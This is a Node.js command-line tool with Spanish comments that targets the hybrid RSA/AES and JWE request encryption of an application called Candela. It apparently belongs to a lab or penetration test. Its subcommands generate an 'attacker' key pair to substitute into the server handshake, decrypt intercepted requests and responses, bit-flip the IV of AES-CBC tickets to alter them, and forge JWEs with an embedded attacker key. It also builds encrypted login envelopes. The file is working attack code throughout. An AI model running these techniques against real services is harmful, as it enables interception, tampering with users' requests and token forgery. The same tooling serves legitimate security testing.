#!/usr/bin/env node
/**
 * candela-hybrid.js - navaja suiza para el cifrado híbrido x-key / x-iv y JWE de Candela (sin dependencias).
 *
 *  genkeys [prefijo]                                  -> genera prefijo.pub.pem / prefijo.key.pem (+ .pub.b64 para x-client-pubkey)
 *  server-key <baseUrl>                               -> descarga la llave pública real del handshake a server.pub.pem
 *  encrypt <pub.pem> '<json>'                         -> imprime x-key, x-iv, data (y la query string lista)
 *  decrypt <key.pem> <x-key> <x-iv> <data>            -> descifra (request descifrado con tu llave sustituta o response hacia tu x-client-pubkey)
 *  flip <ticketB64> <offset> <charActual> <charNuevo> -> bit-flipping del IV de un ticket AES-CBC
 *  jwe <baseUrl> <key-prefijo> '<payloadJson>'        -> crea un JWE hacia el servidor con tu jwk embebido en el header
 *  jwe-decrypt <key.pem> <jwe>                        -> descifra un JWE con tu llave privada
 *  gk3 <baseUrl> <token> '<json>'                     -> gatekeeper v3 (JWE dir/A256GCM + x-key/x-iv): cifra, envía y descifra
 *  gk3-open <aesKeyHex> <jwe>                         -> descifra un JWE dir (request o response del gatekeeper v3)
 *
 *  Login cifrado (sobre {tau, phi, kappa} en /graphql):
 *  rsa-open <key.pem> <base64>                        -> descifra un campo con tu llave privada (RSA-OAEP-SHA256) e imprime texto y largo
 *  aes-try <llave> <iv> <base64>                      -> prueba AES-256 en CBC/ECB/CTR/CFB/OFB con esa llave e IV (texto) y muestra qué modo da JSON
 *  env-seal <pub.pem> <llave> <iv> '<json>'           -> arma tau/phi/kappa: AES-256-CBC(llave, iv, json) + RSA-OAEP(pub, llave/iv)
 */
const crypto = require('crypto');
const fs = require('fs');

const OAEP = { padding: crypto.constants.RSA_PKCS1_OAEP_PADDING, oaepHash: 'sha256' };
const b64u = (b) => Buffer.from(b).toString('base64url');
const [cmd, ...a] = process.argv.slice(2);

const cmds = {
  genkeys(prefix = 'attacker') {
    const { publicKey, privateKey } = crypto.generateKeyPairSync('rsa', { modulusLength: 2048 });
    const pub = publicKey.export({ type: 'spki', format: 'pem' });
    fs.writeFileSync(prefix + '.pub.pem', pub);
    fs.writeFileSync(prefix + '.key.pem', privateKey.export({ type: 'pkcs8', format: 'pem' }));
    fs.writeFileSync(prefix + '.pub.b64', Buffer.from(pub).toString('base64'));
    console.log(`OK: ${prefix}.pub.pem, ${prefix}.key.pem, ${prefix}.pub.b64\n\nPara reemplazar en la respuesta del handshake usa este valor JSON de "publicKey":\n${JSON.stringify(pub)}`);
  },
  async 'server-key'(base) {
    const hs = await fetch(base.replace(/\/$/, '') + '/api/secure/handshake').then((r) => r.json());
    fs.writeFileSync('server.pub.pem', hs.publicKey);
    console.log('OK: server.pub.pem (keyId ' + hs.keyId + ')');
  },
  encrypt(pubFile, json) {
    const k = crypto.randomBytes(32), iv = crypto.randomBytes(16);
    const c = crypto.createCipheriv('aes-256-cbc', k, iv);
    const data = Buffer.concat([c.update(JSON.stringify(JSON.parse(json))), c.final()]).toString('base64');
    const xKey = crypto.publicEncrypt({ key: fs.readFileSync(pubFile), ...OAEP }, k).toString('base64');
    const xIv = iv.toString('base64');
    console.log(JSON.stringify({ 'x-key': xKey, 'x-iv': xIv, body: { data }, aesKeyHex: k.toString('hex') }, null, 2));
    console.log('\nQuery string (GET):\n' + new URLSearchParams({ data, 'x-key': xKey, 'x-iv': xIv }).toString());
  },
  decrypt(keyFile, xKey, xIv, data) {
    const k = crypto.privateDecrypt({ key: fs.readFileSync(keyFile), ...OAEP }, Buffer.from(decodeURIComponent(xKey), 'base64'));
    const d = crypto.createDecipheriv('aes-256-cbc', k, Buffer.from(decodeURIComponent(xIv), 'base64'));
    const pt = Buffer.concat([d.update(Buffer.from(decodeURIComponent(data), 'base64')), d.final()]).toString();
    console.log('AES key: ' + k.toString('hex'));
    try { console.log(JSON.stringify(JSON.parse(pt), null, 2)); } catch { console.log(pt); }
  },
  flip(ticket, offset, from, to) {
    const raw = Buffer.from(ticket, 'base64');
    const i = Number(offset);
    raw[i] ^= from.charCodeAt(0) ^ to.charCodeAt(0);
    console.log(raw.toString('base64'));
  },
  async jwe(base, prefix, payload) {
    const jwks = await fetch(base.replace(/\/$/, '') + '/.well-known/jwks.json').then((r) => r.json());
    const enc = jwks.keys.find((k) => k.use === 'enc');
    const myJwk = crypto.createPublicKey(fs.readFileSync(prefix + '.pub.pem')).export({ format: 'jwk' });
    const ph = b64u(JSON.stringify({ alg: 'RSA-OAEP-256', enc: 'A256GCM', kid: enc.kid, jwk: { ...myJwk, kid: 'attacker' } }));
    const cek = crypto.randomBytes(32), iv = crypto.randomBytes(12);
    const c = crypto.createCipheriv('aes-256-gcm', cek, iv);
    c.setAAD(Buffer.from(ph));
    const ct = Buffer.concat([c.update(JSON.stringify(JSON.parse(payload))), c.final()]);
    const ek = crypto.publicEncrypt({ key: crypto.createPublicKey({ key: enc, format: 'jwk' }), ...OAEP }, cek);
    const jwe = [ph, b64u(ek), b64u(iv), b64u(ct), b64u(c.getAuthTag())].join('.');
    console.log(jwe + '\n\nGET ' + base + '/api/secure/jwe/statement?jwe=' + encodeURIComponent(jwe));
  },
  'jwe-decrypt'(keyFile, jwe) {
    const [ph, ek, iv, ct, tag] = jwe.trim().split('.');
    const cek = crypto.privateDecrypt({ key: fs.readFileSync(keyFile), ...OAEP }, Buffer.from(ek, 'base64url'));
    const d = crypto.createDecipheriv('aes-256-gcm', cek, Buffer.from(iv, 'base64url'));
    d.setAAD(Buffer.from(ph));
    d.setAuthTag(Buffer.from(tag, 'base64url'));
    const pt = Buffer.concat([d.update(Buffer.from(ct, 'base64url')), d.final()]).toString();
    console.log('header: ' + Buffer.from(ph, 'base64url').toString());
    try { console.log(JSON.stringify(JSON.parse(pt), null, 2)); } catch { console.log(pt); }
  },
  async gk3(base, token, json) {
    base = base.replace(/\/$/, '');
    const hs = await fetch(base + '/api/gk/v3/handshake').then((r) => r.json());
    const k = crypto.randomBytes(32), iv = crypto.randomBytes(12);
    const ph = b64u(JSON.stringify({ alg: 'dir', enc: 'A256GCM' }));
    const c = crypto.createCipheriv('aes-256-gcm', k, iv);
    c.setAAD(Buffer.from(ph));
    const ct = Buffer.concat([c.update(JSON.stringify(JSON.parse(json))), c.final()]);
    const data = [ph, '', b64u(iv), b64u(ct), b64u(c.getAuthTag())].join('.');
    const headers = { 'Content-Type': 'application/json', 'x-key': b64u(crypto.publicEncrypt({ key: hs.publicKey, ...OAEP }, k)), 'x-iv': b64u(iv), Authorization: 'Bearer ' + token };
    if (process.env.LAB_KEY) headers['x-lab-key'] = process.env.LAB_KEY;
    console.log('→ x-key: ' + headers['x-key'] + '\n→ x-iv:  ' + headers['x-iv'] + '\n→ body:  ' + JSON.stringify({ data }) + '\n→ llave AES (hex): ' + k.toString('hex'));
    const r = await fetch(base + '/api/gk/v3/accounts/detail', { method: 'POST', headers, body: JSON.stringify({ data }) });
    const out = await r.json();
    console.log('← HTTP ' + r.status + ' ' + JSON.stringify(out));
    if (out.data) cmds['gk3-open'](k.toString('hex'), out.data);
  },
  'gk3-open'(keyHex, jwe) {
    const [ph, , iv, ct, tag] = jwe.trim().split('.');
    const d = crypto.createDecipheriv('aes-256-gcm', Buffer.from(keyHex, 'hex'), Buffer.from(iv, 'base64url'));
    d.setAAD(Buffer.from(ph));
    d.setAuthTag(Buffer.from(tag, 'base64url'));
    const pt = Buffer.concat([d.update(Buffer.from(ct, 'base64url')), d.final()]).toString();
    try { console.log('texto plano: ' + JSON.stringify(JSON.parse(pt), null, 2)); } catch { console.log(pt); }
  },
  'rsa-open'(keyPem, b64) {
    const pt = crypto.privateDecrypt({ key: fs.readFileSync(keyPem, 'utf8'), ...OAEP }, Buffer.from(b64, 'base64'));
    console.log(`texto: ${pt.toString('utf8')}\nlargo: ${pt.length} bytes\nhex:   ${pt.toString('hex')}`);
  },
  'aes-try'(key, iv, b64) {
    const k = Buffer.from(key, 'utf8');
    const v = Buffer.from(iv, 'utf8');
    const ct = Buffer.from(b64, 'base64');
    for (const mode of ['cbc', 'ecb', 'ctr', 'cfb', 'ofb']) {
      try {
        const d = crypto.createDecipheriv(`aes-${k.length * 8}-${mode}`, k, mode === 'ecb' ? null : v);
        const pt = Buffer.concat([d.update(ct), d.final()]).toString('utf8');
        let ok = false;
        try { JSON.parse(pt); ok = true; } catch { /* no es JSON */ }
        console.log(`${ok ? '✅' : '  '} AES-${k.length * 8}-${mode.toUpperCase()}: ${pt.replace(/[^\x20-\x7e\u00a0-\uffff]/g, '.')}`);
      } catch (e) {
        console.log(`   AES-${k.length * 8}-${mode.toUpperCase()}: error (${e.message.split('\n')[0]})`);
      }
    }
  },
  'env-seal'(pubPem, key, iv, json) {
    const pub = fs.readFileSync(pubPem, 'utf8');
    JSON.parse(json);
    const c = crypto.createCipheriv('aes-256-cbc', Buffer.from(key, 'utf8'), Buffer.from(iv, 'utf8'));
    const out = {
      tau: Buffer.concat([c.update(json), c.final()]).toString('base64'),
      phi: crypto.publicEncrypt({ key: pub, ...OAEP }, Buffer.from(key, 'utf8')).toString('base64'),
      kappa: crypto.publicEncrypt({ key: pub, ...OAEP }, Buffer.from(iv, 'utf8')).toString('base64'),
    };
    console.log(JSON.stringify(out));
  },
};

if (!cmds[cmd]) {
  console.log(fs.readFileSync(__filename, 'utf8').split('*/')[0]);
  process.exit(1);
}
Promise.resolve(cmds[cmd](...a)).catch((e) => { console.error('Error:', e.message); process.exit(1); });
